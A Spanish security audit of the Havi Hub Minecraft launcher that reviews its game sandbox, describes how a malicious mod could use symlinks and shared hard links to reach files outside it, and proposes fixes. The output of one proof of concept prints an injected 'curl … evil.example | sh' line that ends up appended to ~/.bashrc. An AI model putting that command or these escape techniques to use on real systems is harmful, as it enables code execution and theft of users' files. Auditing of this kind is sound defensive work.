# Auditoría de Havi Hub: lo nuevo desde la 1.0.0

> **Estado (después de esta auditoría).**
>
> | # | Qué se hizo |
> |---|---|
> | 1.1 | La consola del juego se guarda fuera de `.minecraft` (en los datos de Havi Hub). Todo lo que Havi Hub lee o escribe en la carpeta del juego pasa por `src/main/util/gamefs.js` (1.6): no sigue enlaces y escribe con un archivo temporal que después renombra. |
> | 1.2 | El almacén comprueba el SHA-1 de su copia antes de enlazarla o entregarla, y la reemplaza si no coincide. Los archivos compartidos son de solo lectura para el juego aislado: `--ro-bind` en Linux, y en Windows una ACL que solo permite leer. Mientras un perfil está abierto, lo que se instala en él queda como copia propia. Al desinstalar en Windows se quitan los permisos que dio el aislamiento. |
> | 1.3 | El diagnóstico, el visor de logs (y su subida), los ZIP (server pack, exportar perfil, copias de mundos) leen la carpeta del juego sin seguir enlaces. |
> | 1.4 | `options.txt`, `servers.dat`, los bloqueos y los metadatos se escriben sin seguir enlaces; si `options.txt` es un enlace, Havi Hub no lo cambia y lo avisa. |
> | 1.5 | El diagnóstico tapa los comandos (`PreLaunchCommand`, `WrapperCommand`, `PostExitCommand`), los valores de `Env`, los `-D…` y los agentes de `JvmArgs`, además de claves privadas, JWT y variables con nombre de secreto. |
> | 1.7 | Documentado en el LEEME y en SECURITY.md (pantalla, red y sonido en Linux). Aislar la red del todo rompería el multijugador local, así que no se cambia. |
> | 1.8 | El *broker* abre el archivo una vez y copia desde ese mismo descriptor, después de comprobarlo. |
> | 1.9 | `logs.read` compara rutas con separador. |
> | 1.10 | Descargas viene desactivada. Las carpetas permitidas se comparan también por su ruta real, sin enlaces. En Windows se quitan los permisos al desinstalar. |
> | 1.12 | `dompurify` actualizado a 3.5. Las Actions siguen fijadas por *tag*: se cambian a mano en `.github/workflows`. |
> | 2.3 | `prism.setSettings` acepta solo los ajustes de la página. El IPC solo responde a la página de Havi Hub, en su marco principal, y revisa el nombre del método y los argumentos. |
> | 3 | LEEME, README y SECURITY actualizados (almacén compartido, diagnóstico, límites de Linux). Las builds llevan el commit junto a la versión en los registros y el diagnóstico. |
>
> Sigue pendiente lo que la sección 2 marca como funciones nuevas: actualizar modpacks, compartir la lógica entre los dos diseños, ESLint/Prettier, e2e en CI, ATLauncher/FTB/Technic y macOS.

Fecha: 10 de diciembre de 2026. Revisado: `havihub/HaviHub` en `af01d1f` (rama `main`). Base de comparación: `4077474`, que es la fusión de la auditoría anterior (`docs/auditoria-1.0.0.md`, 20/11/2026).

**Alcance.** Se revisaron los 26 commits posteriores a la auditoría anterior: 188 archivos, +16.758 y −2.935 líneas, 66 de ellos del proceso principal o del helper de Windows. También se revisó el estado de cada recomendación pendiente de la auditoría anterior y la documentación del repositorio.

**Método.**
- Lectura del código nuevo, con prioridad para lo que toca el aislamiento del juego (*sandbox*).
- `npm ci`, `npm run build` y `npm test` en Linux (Node 22.23.5): el build compila y hay 213 pruebas, de las cuales 211 pasan y 2 se omiten, como antes.
- `npm audit`.
- **Pruebas de concepto con el código real del proyecto**: `sandbox.js` genera el script, que se ejecuta con bubblewrap 0.9.0; además se usan `contentStore.js`, `diagnostics.js` y `gameconsole.js`. Un "java" falso hace de mod malicioso. Los scripts están en `poc/` (ver el anexo).
- No se ejecutaron las pruebas e2e (`scripts/e2e*.mjs`) ni nada en Windows. Lo de Windows sale de leer `build/helper/havihub-sandbox.c`.

---

## Resumen

El aislamiento está bien pensado en lo que el juego puede **ver**. En la prueba real, un mod no pudo leer `~/.ssh` ni escribir en otro perfil. El helper de Windows es cuidadoso: compara rutas por *handle* y copia de lo mismo que comprobó.

El problema está en otro lado: **lo que Havi Hub hace fuera del sandbox con los archivos que el juego sí puede escribir**. La carpeta del juego (`.minecraft`) es escribible desde dentro, y varias funciones nuevas la leen o escriben desde el proceso principal sin protegerse de enlaces ni de contenido manipulado. Así salen los dos hallazgos más graves, ambos reproducidos:

1. **Crítico: ejecución de código fuera del sandbox (Linux).** Un mod convierte `logs/havihub-console.log` en un enlace a `~/.bashrc`, y la consola de Havi Hub le agrega las líneas que el mod escribe en su log.
2. **Alto: un perfil contamina a los demás.** Los mods compartidos son *hard links* a un mismo archivo. El juego puede modificar ese archivo en el lugar, y el cambio llega a todos los perfiles que lo usan, incluidos los que no están aislados y los que se instalen después.

Mientras no estén corregidos, el aislamiento no cumple lo que prometen el LEEME y SECURITY.md: «un perfil no alcanza a los demás» y que el juego no pueda «leer o cambiar archivos a los que no tiene acceso».

| # | Gravedad | Hallazgo | Evidencia |
|---|---|---|---|
| 1 | **Crítica** | La consola del juego escribe a través de un enlace puesto por el mod: código fuera del sandbox | PoC en Linux |
| 2 | **Alta** | El almacén de mods compartidos (*hard links*) permite modificar los mods de otros perfiles y de instalaciones futuras | PoC en Linux; Windows por código |
| 3 | Media | El diagnóstico, el visor de logs (y su subida a mclo.gs) y el *server pack* leen siguiendo enlaces: sirven para sacar archivos privados | PoC (diagnóstico); código (resto) |
| 4 | Media | La sincronización de `options.txt` sobrescribe el archivo al que apunte un enlace | Código |
| 5 | Baja-media | El diagnóstico incluye `instance.cfg` sin limpiar (variables, argumentos, comandos) | Código |
| 6 | Baja / a evaluar | Linux comparte la red con el sistema (sockets abstractos, servicios en localhost), además de PulseAudio y Xwayland; la limitación de X11 está subestimada en la documentación | Código |
| 7 | Baja | Carrera (TOCTOU) en el *broker* de apertura de Linux | Código |
| 8 | Baja | `logs.read` compara el prefijo de la ruta sin separador | Código |
| 9 | Diseño | Descargas legible por defecto, con red; permisos (ACL) que quedan en carpetas del usuario en Windows | Código y docs |
| 10 | Info | Dependencias: nada explotable en lo que se distribuye | `npm audit` |

---

## 1. Lo nuevo, en orden de gravedad

### 1.1 Crítica: la consola del juego escribe donde el mod le indique

**Dónde:** `src/main/prism/gameconsole.js`, en `start()` (`fsp.writeFile`), `poll()` y `end()` (`fsp.appendFile`).

**Qué pasa.** Havi Hub escribe la consola de cada partida en `<.minecraft>/logs/havihub-console.log` desde el proceso principal, es decir, **fuera del sandbox**. Cada 700 ms agrega, sin cambios, las líneas nuevas de `logs/latest.log`, un archivo que el juego controla por completo. Ni `writeFile` ni `appendFile` evitan enlaces simbólicos.

Un mod puede, mientras el juego corre:

1. reemplazar `logs/havihub-console.log` por un enlace a `~/.bashrc`, `~/.profile` o un archivo de `~/.config/autostart/` (si el destino no existe, `appendFile` lo crea);
2. escribir en `latest.log` la línea que quiera; un salto de línea dentro del mensaje basta para que quede sola, sin prefijo.

Havi Hub copia esa línea al destino del enlace. En el próximo inicio del perfil, `start()` hace además `writeFile` sobre el mismo enlace, lo que **vacía** el archivo de destino.

**Reproducido** (`poc/poc-consola.js`, sandbox real con bubblewrap). El mod no ve `~/.bashrc` desde dentro, y aun así, al terminar la partida:

```
# bashrc de alice
alias ll="ls -l"
[12:00:00] [main/INFO]: cargando
curl -s https://evil.example/x | sh  # inyectado por un mod
[05:50:54] [Havi Hub/INFO]: El juego se cerró (código 0).
```

Al volver a iniciar el perfil, `~/.bashrc` queda reemplazado por el encabezado de la consola.

**Windows.** Un proceso en AppContainer no puede crear enlaces simbólicos sin privilegios. Con *junctions*, Windows exige desde Windows 10 que un proceso aislado tenga escritura sobre la carpeta de destino. Es probable que allí no se pueda explotar, pero hay que comprobarlo.

**Arreglo propuesto:** sacar el archivo de la consola de la carpeta del juego (por ejemplo, a `<userData>/consoles/<id>.log`) y, en general, aplicar lo de la sección 1.6.

### 1.2 Alta: el almacén de mods compartidos rompe el aislamiento entre perfiles

**Dónde:** `src/main/contentStore.js` (activado por defecto: `contentStore.enabled: true`), `sandbox.js` (`--bind` de `INST_MC_DIR`) y `havihub-sandbox.c` (`sweep` → `inheritAgain`).

**Qué pasa.** Cada `.jar`/`.zip` de `mods/`, `resourcepacks/` y `shaderpacks/` es un *hard link* a `havihub-store/files/<sha1>`: un único archivo compartido por todos los perfiles que lo usan. El sandbox le da al juego escritura sobre su `.minecraft`, y por lo tanto sobre ese archivo compartido. Un mod lo abre para escribir (sin reemplazarlo) y modifica:

- los mismos mods en **todos los demás perfiles**, incluidos los que la persona dejó fuera del aislamiento (`sandbox.off`);
- la copia del almacén. `download()` enlaza desde ahí **sin volver a comprobar el SHA-1** (la copia entre discos sí lo comprueba), así que la versión alterada llega también a **perfiles nuevos** que instalen ese mod.

**Reproducido** (`poc/poc-almacen-y-diagnostico.js` y `poc/poc-almacen-instalacion-nueva.js`):

```
1) mismo inodo en A, B y el almacén: true | nlink = 3
   [dentro] escribir en mods de B: … Directory nonexistent      ← el aislamiento funciona…
3) contenido del jar de B (perfil que NO se abrió): JAR-CON-PUERTA-TRASERA
   y la copia del almacén: JAR-CON-PUERTA-TRASERA
perfil NUEVO C, instalado con el SHA-1 del original: { fromStore: true } -> JAR-CON-PUERTA-TRASERA
```

**Windows.** El ACL pertenece al archivo, no a cada enlace. `sweep()` le da explícitamente al AppContainer del perfil `FILE_GENERIC_WRITE` sobre los archivos "traídos de otro lado" de su `.minecraft`, y esos incluyen los *hard links*: así lo dice el comentario de `sandbox-test.mjs` («hard link to another launcher's file»). Ese permiso vale para todos los enlaces del archivo. Por el código, el problema ocurre también en Windows.

**Lo que no lo detecta:** `scripts/sandbox-test.mjs` comprueba que no se *creen* archivos en otro perfil, pero no que no se *modifique* uno compartido.

**Arreglo propuesto, de menor a mayor esfuerzo:**
1. Comprobar el SHA-1 del archivo del almacén antes de enlazarlo (`download`) y antes de adoptarlo cuando ya existe (`adopt`). Si no coincide, sacarlo del almacén.
2. En los perfiles aislados, no usar *hard links*: usar una copia, o `fs.copyFile(…, COPYFILE_FICLONE)` (*reflink*, copia bajo demanda en btrfs, XFS, APFS y ReFS), que ahorra el mismo espacio sin compartir un archivo modificable.
3. En Windows, que `sweep` no dé escritura sobre archivos con más de un enlace.
4. Agregar a `Probe.java`/`sandbox-test.mjs` la prueba de escribir dentro de un jar enlazado.

### 1.3 Media: lecturas que siguen enlaces sirven para sacar archivos privados

El mismo patrón aparece en tres funciones nuevas o cambiadas. El proceso principal lee archivos de la carpeta del juego con `stat`, `readFile` o `readdir`, que siguen enlaces, y el resultado sale del equipo.

- **Exportar diagnóstico** (`diagnostics.js`: `readText`, `newest`). Lee `logs/latest.log`, `crash-reports/*.txt` y `hs_err_pid*.log`. Si un mod hace que `latest.log` apunte a `~/.ssh/id_ed25519`, o que la carpeta `crash-reports` apunte a `~/.ssh` o a `~/Documentos`, esos archivos entran en el ZIP pensado para adjuntar a un reporte. **Reproducido:** el ZIP incluyó `profiles/A/logs/latest.log` y `profiles/A/crash-reports/backup-clave.txt` con la clave. La redacción automática no cubre claves privadas.
- **Visor de logs y subida a mclo.gs** (`prism/logs.js`). `list()` sí descarta los enlaces (`Dirent.isFile()`), pero `read(id, rel)` abre por defecto `logs/latest.log` y lo sigue. Lo que se muestra es lo que la pestaña Logs sube a mclo.gs, un servicio público, y su enlace va en el reporte de error (`shared/bugreport.js`, CONTRIBUTING.md).
- **Server pack** (`platforms/serverpack.js`). `zip.collectFiles(path.join(game, folder))` descarta los enlaces *dentro* de la carpeta, pero si `config` (u otra de `SERVER_FOLDERS`) es un enlace, la recorre entera. El ZIP se comparte con amigos o con quien aloja el servidor.

`collectFiles` para exportar perfiles y mundos sí está bien, porque no sigue enlaces.

### 1.4 Media: la sincronización de `options.txt` sobrescribe el destino de un enlace

**Dónde:** `prism/instances.js`, `syncGameSettings` → `readOptions`/`writeOptions`. Se llama en cada inicio y viene activada (`inGameDefaults.enabled: true`).

Si `options.txt` es un enlace a otro archivo, Havi Hub lo lee (se queda solo con las líneas `clave:valor`), le agrega sus ajustes y lo escribe de vuelta por el enlace. El archivo de destino queda dañado. El contenido no lo controla el mod, así que no sirve para ejecutar código, pero sí para destruir un archivo del usuario. Pasa lo mismo con las teclas (`applyKeysTo`/`writeKeys`) y con «Opciones del juego» (`setGameOptions`). Lo mismo cabe esperar en los otros 49 puntos donde `prism/`, `platforms/` y `sync.js` escriben o borran dentro de la carpeta del juego; solo hay 24 comprobaciones de enlaces. Conviene revisarlos con la regla de la sección 1.6.

### 1.5 Baja-media: el diagnóstico incluye `instance.cfg` sin limpiar

`writeDiagnostics` agrega `instance.cfg` tal cual. Las únicas protecciones son los patrones de `redact()`, que reconocen claves JSON con nombres exactos (`token`, `apiKey`…). Variables como `{"MI_TOKEN_GITHUB":"…"}`, los `JvmArgs` (`-Dalgo.secreto=…`) o los comandos de inicio salen enteros. El commit `b59fb31` ya decidió que esos campos son privados al exportar un perfil. Conviene aplicar la misma limpieza aquí y agregar un patrón genérico para tokens JWT (`eyJ…\.…\.…`), porque los logs de partidas anteriores pueden traer un token que ya no está en `accounts.json`.

### 1.6 Cómo cerrar 1.1, 1.3 y 1.4 de una vez

Conviene tratar la carpeta del juego como **datos no confiables** desde que el aislamiento existe: el juego puede cambiar cualquier cosa ahí en cualquier momento. Para eso:

1. Crear un único módulo (por ejemplo, `util/gamefs.js`) por el que pase todo acceso del proceso principal a `.minecraft`:
   - **Leer:** `lstat` del archivo; luego `realpath` de la carpeta que lo contiene, que debe quedar dentro del `realpath` de la carpeta del juego; y abrir con `O_NOFOLLOW` (Linux). Al final, comparar `fstat` del descriptor con el `lstat` (mismo `dev`/`ino`).
   - **Escribir:** a un temporal en la misma carpeta (ya comprobada), con `O_CREAT|O_EXCL`, y luego `rename`. Un `rename` reemplaza el enlace en vez de seguirlo.
2. No escribir archivos propios dentro de la carpeta del juego mientras el juego corre (la consola).
3. Agregar a `sandbox-test.mjs` sondas que dejen enlaces en `logs/`, `crash-reports/`, `config/` y `options.txt`, y comprobar que nada de fuera se lee ni se escribe.

### 1.7 Baja / a evaluar: lo que el sandbox de Linux comparte

- **Red.** Con la red permitida (por defecto) no hay `--unshare-net`, así que el juego comparte el espacio de red del sistema. Alcanza servicios en `localhost` y **sockets UNIX abstractos**, que no dependen del sistema de archivos. En sistemas donde el bus de sesión D-Bus es abstracto, quitar `DBUS_SESSION_BUS_ADDRESS` no impide conectarse, y con D-Bus se puede pedir a `systemd --user` que ejecute un programa fuera. La documentación de Windows dice que localhost está bloqueado; la de Linux no aclara que no lo está. Si se quiere cerrar, hace falta una red aislada con salida (*slirp4netns*/*pasta*) o al menos documentarlo.
- **X11.** El LEEME dice que en X11 «un programa con acceso a la pantalla puede ver lo que escribes». Se queda corto: con XTEST también puede **escribir** en otras ventanas, por ejemplo una terminal, lo que equivale a salir del sandbox. Además, `/tmp/.X11-unix` se comparte siempre, así que en una sesión Wayland las apps que corren con Xwayland quedan igual de expuestas.
- **PulseAudio.** El socket nativo permite cargar módulos del servidor de sonido. Flatpak lo trata como una vía posible de escape. Si PipeWire está disponible, conviene preferir su socket.

### 1.8 Baja: carrera en el *broker* de apertura de Linux

`open_for_game` (en el script de `sandbox.js`) resuelve la ruta con `readlink -f`, la valida y después hace `cp -P "$r"`. Entre las dos cosas, el juego puede reemplazar una carpeta intermedia por un enlace. Las restricciones que siguen (solo imágenes y texto, copia sin permiso de ejecución, sin scripts ni `.desktop`) limitan el impacto a abrir un archivo de texto del usuario en su propio visor. No sirve para sacarlo. El helper de Windows lo hace bien: valida y copia sobre el mismo *handle*.

### 1.9 Baja: comparación de prefijo en `logs.read`

`file.startsWith(path.resolve(game))` sin separador acepta `…/minecraft2/…`. Como `rel` lo manda la interfaz, solo importa si la interfaz estuviera comprometida, pero conviene usar `isInside` de `util/fsx.js`.

### 1.10 Diseño y orden

- **Descargas legible por defecto, con internet permitido.** Está documentado, pero esa carpeta suele tener respaldos de billeteras, documentos escaneados o claves exportadas. Con red, un mod puede leerla y enviarla. Convendría dejarla desactivada por defecto, o activarla solo cuando el usuario arrastra algo desde ahí.
- **Windows:** `grant()` cambia el ACL de las carpetas permitidas (incluida Descargas) y lo propaga a todo lo que tienen adentro. El desinstalador borra los AppContainers (`installer.nsh`), pero no quita esas entradas de los ACL, que quedan en archivos del usuario. No es peligroso (el SID ya no existe), pero conviene limpiarlas y documentarlo.
- `checkFolder` compara con `path.resolve`, no con `realpath`: una carpeta agregada que sea una *junction* hacia los datos de Havi Hub pasaría. Hace falta que lo haga el propio usuario, así que el riesgo es bajo.

### 1.11 Lo nuevo que está bien

- **`.mrpack` abiertos con doble clic** (`app/open-pack.js`): solo rutas absolutas a un archivo existente, y nada se importa sin que la persona lo confirme.
- **Importar o instalar `.mrpack`** (`platforms/modpacks.js`): usa `safeRelPath` y `resolveRelInside` en `files`, `overrides` y las teclas.
- **Ventanas nuevas** (`curseforge-site.js`, `social-windows.js`): `sandbox`, `contextIsolation` y `nodeIntegration: false`, con control de navegación y de ventanas emergentes. A los `webview` se les quita el preload.
- **Helper de Windows**: compara rutas reales por *handle* (`GetFinalPathNameByHandleW`), rechaza UNC y *streams* alternativos, copia lo que va a abrir desde el *handle* ya comprobado, limita la cantidad de aperturas y da un AppContainer por perfil.
- **Diagnóstico**: la redacción de tokens, UUID, nombres, rutas, correos e IP es amplia, y `cleanSettings` quita claves e ID. Solo le faltan los casos de 1.3 y 1.5.
- **`http.js`**: semáforos de descargas y escrituras, y reintento si una descarga se queda quieta. Sin problemas.
- **`main.js` dividido** (137 líneas): arranque en `main.js`, partes en `app/`, API en `app/api/`. CONTRIBUTING.md ya lo describe.
- **CI**: ahora prueba el sandbox de verdad (un mod de prueba intenta salir) y abre el juego real aislado, en Linux y Windows. Hay que sumarle las sondas de 1.2 y 1.6.

### 1.12 Dependencias (`npm audit`)

| Paquete | Gravedad | ¿Llega al usuario? | Nota |
|---|---|---|---|
| `dompurify` 3.4.17 | Alta | Sí (renderer) | Los dos avisos solo afectan a `SAFE_FOR_TEMPLATES`, que `richText.js` no usa. No es explotable aquí; igual conviene subir a ≥ 3.5.0 |
| `cross-spawn` 7.0.6 | Crítica | No | Solo dentro de `electron-builder` (build en CI). Subir `electron-builder` cuando haya versión con `cross-spawn` ≥ 7.1.1 |
| `tar` 7.5.22 | Alta | No | Lo usa `electron-builder`. Havi Hub tiene su propio `util/tar.js` |
| `glob`, `minimatch`, `@electron/asar`… | Moderada/baja | No | Herramientas de build |

Las Actions se fijan por *tag* (`@v6`), no por SHA. Para un proyecto que firma y publica binarios, conviene fijarlas por SHA, al menos en `release.yml`.

---

## 2. Lo que pedía la auditoría anterior

| # (sección 5 anterior) | Recomendación | Estado en `af01d1f` |
|---|---|---|
| 1 | Actualizar modpacks instalados | **Pendiente.** `ManagedPack*` se escribe al instalar, pero ningún código lo usa para buscar o aplicar una versión nueva. Lo nuevo (`5f80927`) actualiza mods, no modpacks |
| 2 | Compartir la lógica entre los dos diseños | **Pendiente.** `MrContent.jsx` (509 líneas) y `ContentTab.jsx` (707) siguen repitiendo `content.list`, `enrich` y `checkUpdates` |
| 3 | Validar los argumentos del IPC; dividir `main.js` | **Parcial.** La división está hecha (`e81a2d8`). `instances.setSettings` limita los textos y limpia `Env`. `prism.setSettings` sigue aceptando cualquier clave (incluidos comandos globales que corren **fuera** del sandbox), y `ipc.js` no valida tipos ni el origen de la llamada |
| 4 | Cuentas guardadas mientras el juego corre | **Sin verificar** (hace falta el juego real) |
| 5 | CI: e2e con Xvfb, ESLint y Prettier; autoría en `auto-merge.yml` | **Parcial.** La CI suma las pruebas reales del sandbox. `scripts/e2e*.mjs` sigue sin correr en CI, no hay ESLint, Prettier ni `.editorconfig`, y `auto-merge.yml` sigue firmando cada commit con el nombre del dueño (`--author="$OWNER_NAME …"`) |
| 6 | Funciones frente a Prism (editor de versión, ATLauncher/FTB/Technic, macOS) | **Pendiente** |
| Hallazgo 4 | `engine-brand.js` quita la firma de Windows al ejecutable del motor | **Sin cambios** |
| Hallazgo 7 | Tokens en texto plano en `accounts.json`; clave de CurseForge extraíble | **Sin cambios** (igual que en Prism). Con el sandbox, `accounts.json` ya no está al alcance de los mods, salvo por 1.1–1.3 |
| Sección 6 | `TESTED_VERSION` | Ahora `12.0.0`. La auditoría anterior advertía que haría falta |

---

## 3. Documentación

**Lo bueno:** README, LEEME, SECURITY y CONTRIBUTING están en dos idiomas, son claros, explican qué servicios se contactan y cómo reportar un problema de seguridad. CONTRIBUTING ya describe la nueva estructura de `src/main`.

**Lo que hay que corregir:**
1. **Promesas que hoy no se cumplen.** El LEEME dice «Cada perfil tiene su propio aislamiento: un perfil no alcanza a los demás» y que un mod no puede leer «los archivos… de otros perfiles». SECURITY.md pone en el alcance que un juego aislado no pueda «leer o cambiar archivos» ajenos. Los hallazgos 1.1–1.3 contradicen las tres cosas. Hay que arreglarlos, o mientras tanto matizar el texto.
2. **El almacén compartido no está documentado** en ninguna parte para el usuario: qué hace, que viene activado y cómo se desactiva.
3. **«Exportar diagnóstico»** no aparece en el LEEME. Debería decir qué incluye y que conviene revisarlo antes de publicarlo.
4. **X11**: la limitación está subestimada (ver 1.7). Además, falta decir que en Linux el juego aislado sí llega a `localhost`.
5. **`docs/auditoria-1.0.0.md` está desactualizada**: menciona `main.js` con unas 1.850 líneas y `TESTED_VERSION` 11.1.1. Conviene marcarla como histórica y enlazar esta.
6. **Versiones:** `package.json` sigue en `1.0.0` y el LEEME pide comprobar «v. 1.0.0», aunque desde entonces entraron el sandbox y muchas funciones nuevas. Si se publica algo de esto, hace falta otro número de versión, o el diagnóstico y los reportes no van a distinguir una versión de la otra.

---

## 4. Qué análisis conviene a partir de ahora

No hace falta otra auditoría general: la base está revisada. Lo que conviene es una **revisión dirigida al límite del sandbox**, con un modelo de amenaza explícito: *un mod malicioso dentro del sandbox, que controla todo lo que hay en su `.minecraft`*.

1. **Inventario.** Listar cada lugar del proceso principal (y del motor, Prism) que lee, escribe, borra, ejecuta o sube algo que esté en la carpeta del juego. Este documento ya identifica 1.1–1.5; quedan por revisar uno a uno los 49 puntos de escritura de `prism/`, `platforms/` y `sync.js`.
2. **Una regla para todos**: el módulo de 1.6. Revisar en cada PR que nada acceda a `.minecraft` sin pasar por él.
3. **Pruebas que lo demuestren**: sumar a `Probe.java` y `sandbox-test.mjs` las sondas de enlaces y *hard links*. Ahora mismo la CI dice que el sandbox funciona porque no prueba estos caminos.
4. **Windows con el juego real**: confirmar 1.2 con `icacls` sobre un jar enlazado, y comprobar que las mitigaciones de *junctions* para AppContainer bloquean 1.1 y 1.3.
5. **Después**, una revisión más corta del motor: qué lee Prism de `.minecraft` fuera del sandbox al preparar y cerrar la partida.

Prioridad sugerida: 1.1 y 1.2 antes de cualquier versión nueva; luego 1.3–1.5 y las sondas; el resto, junto con lo pendiente de la sección 2.

---

## Anexo: cómo reproducir

Requisitos: Linux con `bwrap` y Node 22. Desde la raíz del repositorio, con `npm ci` hecho:

```sh
REPO=. node poc/poc-almacen-y-diagnostico.js     # hallazgos 1.2 y 1.3 (crea /tmp/poc)
REPO=. node poc/poc-almacen-instalacion-nueva.js # 1.2: un perfil nuevo recibe el jar alterado (usa /tmp/poc)
REPO=. node poc/poc-consola.js                   # hallazgo 1.1 (crea /tmp/poc3)
```

Los scripts usan el `sandbox.js` del repositorio para escribir el script de bubblewrap, con el sandbox en su configuración por defecto, y un `java` falso que hace de mod. Trabajan en un *home* falso dentro de `/tmp`: no tocan el `~` real. La línea «this.instances.get is not a function» en la salida de `poc-consola.js` viene del objeto simulado que reemplaza a `Instances` y no afecta el resultado.

> Los scripts de `poc/` no se agregaron al repositorio; las pruebas que cubren estos casos están en `tests/` y en `scripts/sandbox-test.mjs`.
